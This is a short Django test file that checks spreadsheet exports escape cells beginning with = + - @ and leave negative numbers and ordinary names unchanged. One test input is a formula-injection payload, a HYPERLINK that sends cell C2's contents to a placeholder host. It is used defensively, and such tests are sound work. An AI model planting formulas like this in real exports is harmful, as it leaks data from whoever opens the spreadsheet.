"""Texto que começa com = + - @ não vira fórmula no Excel do escritório (planilhas exportadas)."""

from decimal import Decimal

from django.test import SimpleTestCase

from empresas.copia import _celula
from folha.relatorios import formatar


class SemFormulaTests(SimpleTestCase):
    def test_texto_perigoso_ganha_apostrofo(self):
        perigoso = '=HYPERLINK("http://exemplo.com/?"&C2;"ver")'
        self.assertEqual(formatar(perigoso, "texto", planilha=True), "'" + perigoso)
        self.assertEqual(_celula(perigoso), "'" + perigoso)
        self.assertEqual(_celula("@SOMA(A1)"), "'@SOMA(A1)")

    def test_numero_negativo_e_texto_comum_ficam_iguais(self):
        self.assertEqual(formatar(Decimal("-10.5"), "moeda", planilha=True), "-10,50")
        self.assertEqual(_celula(Decimal("-1")), "-1")
        self.assertEqual(_celula("Maria Silva"), "Maria Silva")
        self.assertEqual(formatar("Maria Silva", "texto", planilha=True), "Maria Silva")
